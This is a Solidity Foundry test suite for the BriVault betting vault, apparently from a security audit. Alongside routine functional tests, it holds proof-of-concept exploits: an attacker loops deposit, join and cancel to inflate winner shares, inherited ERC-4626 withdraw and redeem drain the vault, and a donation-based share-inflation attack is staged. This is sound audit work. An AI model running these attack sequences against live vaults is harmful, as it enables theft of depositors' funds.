// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test, console, console2} from "forge-std/Test.sol";
import {BriVault} from "../src/briVault.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {MockERC20} from "./MockErc20.t.sol";
import {MockUSDC} from "./MockUSDC.t.sol";


contract BriVaultTest is Test {
    uint256 public participationFeeBsp;
    uint256 public eventStartDate;
    uint256 public eventEndDate;
    address public participationFeeAddress;
    uint256 public minimumAmount;

    // Vault contract
    BriVault public briVault;
    MockERC20 public mockToken;
    MockUSDC public mockUSDC;

    // Users
    address owner = makeAddr("owner");
    address user1 = makeAddr("user1");
    address user2 = makeAddr("user2");
    address user3 = makeAddr("user3");
    address user4 = makeAddr("user4");
    address user5 = makeAddr("user5");
    address attacker = makeAddr("Attacker");

    string[48] countries = [
        "United States", "Canada", "Mexico", "Argentina", "Brazil", "Ecuador",
        "Uruguay", "Colombia", "Peru", "Chile", "Japan", "South Korea",
        "Australia", "Iran", "Saudi Arabia", "Qatar", "Uzbekistan", "Jordan",
        "France", "Germany", "Spain", "Portugal", "England", "Netherlands",
        "Italy", "Croatia", "Belgium", "Switzerland", "Denmark", "Poland",
        "Serbia", "Sweden", "Austria", "Morocco", "Senegal", "Nigeria",
        "Cameroon", "Egypt", "South Africa", "Ghana", "Algeria", "Tunisia",
        "Ivory Coast", "New Zealand", "Costa Rica", "Panama", "United Arab Emirates", "Iraq"
    ];

    function setUp() public {
        participationFeeBsp = 150; // 1.5%
        eventStartDate = block.timestamp + 2 days;
        eventEndDate = eventStartDate + 31 days;
        participationFeeAddress = makeAddr("participationFeeAddress");
        minimumAmount = 0.0001 ether;

        mockToken = new MockERC20("Mock Token", "MTK");
        mockUSDC = new MockUSDC();
        mockUSDC.mint(user1, 100e6);
        mockUSDC.mint(user2, 100e6);
        mockUSDC.mint(user3, 100e6);
        
        uint256 minimumAmountUSDC = 1e6;

        mockToken.mint(owner, 20 ether);
        mockToken.mint(user1, 1200 ether);
        mockToken.mint(user2, 20 ether);
        mockToken.mint(user3, 20 ether);
        mockToken.mint(user4, 20 ether);
        mockToken.mint(user5, 20 ether);
        mockToken.mint(attacker, 200 ether);

        

        vm.startPrank(owner);
        briVault = new BriVault(
            IERC20(address(mockToken)), // replace `address(0)` with actual _asset address
            participationFeeBsp,
            eventStartDate,
            participationFeeAddress,
            minimumAmount,
            eventEndDate
        );

        briVault.approve(address(mockToken), type(uint256).max);

          vm.stopPrank();
    }

    function testSetCountryOnlyOwner() public {
        vm.startPrank(owner);
        briVault.setCountry(countries);
        string memory result = briVault.getCountry(2);
        assertEq(result, "Mexico");
    }

    function testOwnerIsSetCorrectly() public view {
    assertEq(briVault.owner(), owner, "Owner should be deployer");
    }

    function testNotOwnerCannotSetCountry() public {
        vm.prank(user1);
        vm.expectRevert();
        briVault.setCountry(countries);
    }

    function testSetWinner() public {
        vm.startPrank(owner);
        briVault.setCountry(countries);
        vm.warp(eventEndDate + 1);
        string memory winner = briVault.setWinner(2);
        console.log(winner);
        string memory result = briVault.getWinner();
        console.log(result);
        assertEq(result, "Mexico");
    }

    function test_deposit() public {
        vm.startPrank(user1);
        mockToken.approve(address(briVault), 5 ether);
        briVault.deposit(5 ether, user1);
        vm.stopPrank();

        vm.startPrank(user2);
        mockToken.approve(address(briVault), 5 ether);
        briVault.deposit(5 ether, user2);
        vm.stopPrank();

        vm.startPrank(user3);
        mockToken.approve(address(briVault), 5 ether);
        briVault.deposit(5 ether, user3);
        vm.stopPrank();

        vm.startPrank(user4);
        mockToken.approve(address(briVault), 5 ether);
        briVault.deposit(5 ether, user4);
        vm.stopPrank();

        assertEq(mockToken.balanceOf(address(briVault)), 19700000000000000000);
    }

    function test_deposit_after_event_start() public {
        vm.warp(eventStartDate + 3);
        vm.startPrank(user1);
        mockToken.approve(address(briVault), 5 ether);
        vm.expectRevert(abi.encodeWithSignature("eventStarted()"));
        briVault.deposit(5 ether, user1);
        vm.stopPrank();
    }

    function test_joinEvent_noDeposit() public {
        vm.startPrank(user5);
        mockToken.approve(address(briVault), 5 ether);
        vm.expectRevert(abi.encodeWithSignature("noDeposit()"));
        briVault.joinEvent(3);
        vm.stopPrank();
    }

    function test_joinEvent_success() public {
        vm.startPrank(user1);
        mockToken.approve(address(briVault), 5 ether);
        uint256 user1shares = briVault.deposit(5 ether, user1);

        briVault.joinEvent(10);
        console.log("user1 shares", user1shares);
        vm.stopPrank();

        vm.startPrank(user2);
        mockToken.approve(address(briVault), 5 ether);
        uint256 user2shares = briVault.deposit(5 ether, user2);

        briVault.joinEvent(20);
        console.log("user2 shares", user2shares);
        vm.stopPrank();

        vm.startPrank(user3);
        mockToken.approve(address(briVault), 5 ether);
         uint256 user3shares = briVault.deposit(5 ether, user3);
      
        briVault.joinEvent(30);
        console.log("user3 shares", user3shares);
        vm.stopPrank();

        vm.startPrank(user4);
        mockToken.approve(address(briVault), 5 ether);
         uint256 user4shares =  briVault.deposit(5 ether, user4);
    
        briVault.joinEvent(40);
        console.log("user4 shares", user4shares);
        vm.stopPrank();
        
        assertEq(briVault.balanceOf(user1), user1shares);
        assertEq(briVault.balanceOf(user2), user2shares);
        assertEq(briVault.balanceOf(user3), user3shares);
        assertEq(briVault.balanceOf(user4), user4shares);
    }

    function test_cancelParticipation () public {

        vm.startPrank(user1);
        mockToken.approve(address(briVault), 5 ether);
        briVault.deposit(5 ether, user1);
        briVault.cancelParticipation();
        vm.stopPrank();

        assertEq(briVault.stakedAsset(user1), 0 ether);

        assertEq(mockToken.balanceOf(address(participationFeeAddress)), 0.075 ether);
    }

    function test_cancelParticipation_afterEventStart() public {
        vm.startPrank(user1);
        mockToken.approve(address(briVault), 5 ether);
        briVault.deposit(5 ether, user1);
        vm.warp(eventStartDate + 4);
        vm.expectRevert(abi.encodeWithSignature("eventStarted()"));
        briVault.cancelParticipation();
        vm.stopPrank();
    }

    function test_withdraw() public {
        vm.startPrank(owner);
        briVault.setCountry(countries);
        vm.stopPrank();

        vm.startPrank(user1);
        mockToken.approve(address(briVault), 5 ether);
        uint256 user1Shares =  briVault.deposit(5 ether, user1);
        briVault.joinEvent(10);
        uint256 balanceBeforuser1 = mockToken.balanceOf(user1);
        vm.stopPrank();

        vm.startPrank(user2);
        mockToken.approve(address(briVault), 5 ether);
        uint256 user2Shares = briVault.deposit(5 ether, user2);
        briVault.joinEvent(10);
        uint256 balanceBeforuser2 = mockToken.balanceOf(user2);
        vm.stopPrank();

        vm.startPrank(user3);
        mockToken.approve(address(briVault), 5 ether);
        uint256 user3Shares = briVault.deposit(5 ether, user3);
        briVault.joinEvent(30);
        vm.stopPrank();

        vm.startPrank(user4);
        mockToken.approve(address(briVault), 5 ether);
        uint256 user4Shares = briVault.deposit(5 ether, user4);
        briVault.joinEvent(10);
        uint256 balanceBeforuser4 = mockToken.balanceOf(user4);
        vm.stopPrank();

        console.log( user3Shares);
        console.log( user2Shares);
        console.log( user1Shares);
        console.log( user4Shares);

        vm.warp(eventEndDate + 1);
        vm.startPrank(owner);
        briVault.setWinner(10);
        console.log(briVault.finalizedVaultAsset());
        vm.stopPrank();

        vm.startPrank(user1);
        briVault.withdraw();
        vm.stopPrank();

        vm.startPrank(user2);
        briVault.withdraw();
        vm.stopPrank();

        vm.startPrank(user3);
        vm.expectRevert(abi.encodeWithSignature("didNotWin()"));
        briVault.withdraw();
        vm.stopPrank();

        vm.startPrank(user4);
        briVault.withdraw();
        vm.stopPrank();

     assertEq(mockToken.balanceOf(user1), balanceBeforuser1 + 6566666666666666666);
     assertEq(mockToken.balanceOf(user2), balanceBeforuser2 + 6566666666666666666);
     assertEq(mockToken.balanceOf(user4), balanceBeforuser4 + 6566666666666666666);
       
    }

    function testReceiverCanNotGetTheShared() public {
        vm.startPrank(user1);
        mockToken.approve(address(briVault), 5 ether);
        briVault.deposit(5 ether, user2);
        vm.stopPrank();

        console2.log("user balance 1:", briVault.balanceOf(user1));
        console2.log("user balance 2:", briVault.balanceOf(user2));
        assertEq(briVault.balanceOf(user2), 0 );
        
    }


    function testCannotWithdrawAllTheDeposit() public {
        vm.startPrank(user1);
        // balance of user before withdraw should be 20eth
        console.log("user balance before withdraw:", mockToken.balanceOf(user1));
        mockToken.approve(address(briVault), 10 ether);
        // deposite 2 times, each 5 ether 
        briVault.deposit(5 ether, user1);
        briVault.deposit(5 ether, user1);
        // calculate the participationFee for 1 time 5 ether
        uint256 participationFee = (5 ether * participationFeeBsp) / 10000;
        briVault.cancelParticipation();
        vm.stopPrank();

        uint256 BalanceExpected = 20 ether - (participationFee*2);
        uint256 BalanceAfterCancelParticipation = mockToken.balanceOf(user1);

        assert(BalanceExpected > BalanceAfterCancelParticipation);
        assertEq(BalanceAfterCancelParticipation, (15 ether-participationFee));
    }

    function testEventStartLaterThenEventEnd() public{
        BriVault briVaultTimeTesing;
        uint256 eventStartDateLate = block.timestamp + 31 days;
        uint256 eventEndDateEarly = block.timestamp + 2 days;

        vm.startPrank(owner);
        briVaultTimeTesing = new BriVault(
            IERC20(address(mockToken)), 
            participationFeeBsp,
            eventStartDateLate,
            participationFeeAddress,
            minimumAmount,
            eventEndDateEarly
        );
        briVaultTimeTesing.setCountry(countries);
        vm.stopPrank();
        // 3 days after blockchain.block , later than eventEndDateEarly and earlier thaneventStartDateLate
        vm.warp(block.timestamp + 3 days);  

        vm.startPrank(user1);
        mockToken.approve(address(briVaultTimeTesing), 10 ether);
        briVaultTimeTesing.deposit(5 ether, user1);
        briVaultTimeTesing.joinEvent(10);
        briVaultTimeTesing.cancelParticipation();
        vm.stopPrank();

        vm.startPrank(owner);
        vm.expectRevert();
        briVaultTimeTesing.setWinner(10);
        vm.stopPrank();      
    }

    function testSetWinnerOnlyOneUser() public {
        // only 1 people join 
        vm.startPrank(user1);
        mockToken.approve(address(briVault), 10 ether);
        briVault.deposit(5 ether, user1);
        briVault.joinEvent(10);
        vm.stopPrank();

        vm.warp(eventEndDate + 1);
        vm.startPrank(owner);
        uint256 gasbefore= gasleft();
        briVault.setWinner(10);
        uint256 gasAfter= gasleft();
        console2.log("gas used when only 1 user", gasbefore - gasAfter);
        vm.stopPrank();
        
    }

        function testSetWinnerMoreUsers() public {
        // 1st people join 
        vm.startPrank(user1);
        mockToken.approve(address(briVault), 10 ether);
        briVault.deposit(5 ether, user1);
        briVault.joinEvent(10);
        vm.stopPrank();
        // 2nd 
        vm.startPrank(user2);
        mockToken.approve(address(briVault), 10 ether);
        briVault.deposit(10 ether, user2);
        briVault.joinEvent(7);
        vm.stopPrank();

        // 3rd
        vm.startPrank(user3);
        mockToken.approve(address(briVault), 10 ether);
        briVault.deposit(10 ether, user3);
        briVault.joinEvent(4);
        vm.stopPrank();

        vm.warp(eventEndDate + 1);
        vm.startPrank(owner);
        uint256 gasbefore= gasleft();
        briVault.setWinner(10);
        uint256 gasAfter= gasleft();
        console2.log("gas used when more users ", gasbefore - gasAfter);
        vm.stopPrank();
    }

    function testCancelParticipationCauseWrongAssetToWithdraw() public {
        vm.startPrank(user1);
        mockToken.approve(address(briVault), 20 ether);
        briVault.deposit(10 ether, user1);
        briVault.joinEvent(1);
        vm.stopPrank();

        vm.startPrank(attacker);
        mockToken.approve(address(briVault),200 ether);
        
        // for loop deposite join cancel participant 10 times
        for(uint i=0; i<10; i++){
            briVault.deposit(10 ether, attacker);
            briVault.joinEvent(1);
            briVault.cancelParticipation();
        }
        // the totalWinnerShares should be 10 only from the user, but the amount from the attacker will also be calculated
        vm.stopPrank();
        
        vm.warp(block.timestamp + 40 days);
        vm.prank(briVault.owner());
        briVault.setWinner(1);

        assertGt(briVault.totalWinnerShares(), 10 ether);

        console2.log(briVault.totalWinnerShares());
        

    }

    function testCallErc4626FunctionWithdrawUndRedeem() public {
        vm.startPrank(user1);
        mockToken.approve(address(briVault), 20 ether);
        uint256 sharesUser1=briVault.deposit(10 ether, user1);
        briVault.joinEvent(1);
        vm.stopPrank();

        vm.startPrank(user2);
        mockToken.approve(address(briVault), 20 ether);
        uint256 sharesUser2 = briVault.deposit(10 ether, user2);
        briVault.joinEvent(2);
        vm.stopPrank();

        vm.warp(eventEndDate+ 1 days);

        vm.prank(briVault.owner());
        briVault.setWinner(10);

        vm.prank(user1);
        briVault.withdraw(9.85 ether,user1,user1);

        vm.prank(user2);
        briVault.redeem(sharesUser2 ,user2, user2);

        assertGt(mockToken.balanceOf(user1), 10 ether);
        assertGt(mockToken.balanceOf(user2), 10 ether);
        assertEq(mockToken.balanceOf(address(briVault)),0);


    }

    function testTotalWinnerSharesIsOutdated() public {
        // user 1 deposite and join event with 1ETH
        vm.startPrank(user1);
        mockToken.approve(address(briVault), 20 ether);
        briVault.deposit(1 ether, user1);
        briVault.joinEvent(1);
        vm.stopPrank();

        // user 2 deposite and join event with 1ETH
        vm.startPrank(user2);
        mockToken.approve(address(briVault), 20 ether);
        briVault.deposit(1 ether, user2);
        briVault.joinEvent(1);
        vm.stopPrank();

        //user 1 increases deposit significantly
        vm.startPrank(user1);
        briVault.deposit(10 ether, user1);
        vm.stopPrank();

        // set winner and pass the time
        vm.warp(block.timestamp + 40 days);
        vm.prank(briVault.owner());
        briVault.setWinner(1);

        // failed because withdrawu more than the totalAsset
        vm.prank(user1);
        vm.expectRevert();
        briVault.withdraw();
       

        // calculate the asset to withdraw for user 2
        uint256 balanceBeforeWithdrawUser2 = mockToken.balanceOf(user2);
        vm.startPrank(user2);
        briVault.withdraw();
        uint256 balanceAfterWithdrawUser2= mockToken.balanceOf(user2);
        uint256 AssetToWithdrawUser2 = balanceAfterWithdrawUser2 - balanceBeforeWithdrawUser2;

        console2.log("Asset to withdraw for user 2:", AssetToWithdrawUser2);
    }

    function testInflationAttack()public {
        vm.startPrank(user1);
        mockToken.approve(address(briVault), 1 ether);
        uint256 sharesUser1=briVault.deposit(0.001 ether, user1);
        mockToken.transfer(address(briVault), 1000 ether);
        vm.stopPrank();

        vm.startPrank(user2);
        mockToken.approve(address(briVault), 1 ether);
        uint256 sharesUser2 = briVault.deposit(0.001 ether, user2);
        vm.stopPrank();

        console2.log("sharesUser1=", sharesUser1);
        console2.log("sharesUser2=", sharesUser2);

        assert(sharesUser1 > sharesUser2);

    }
}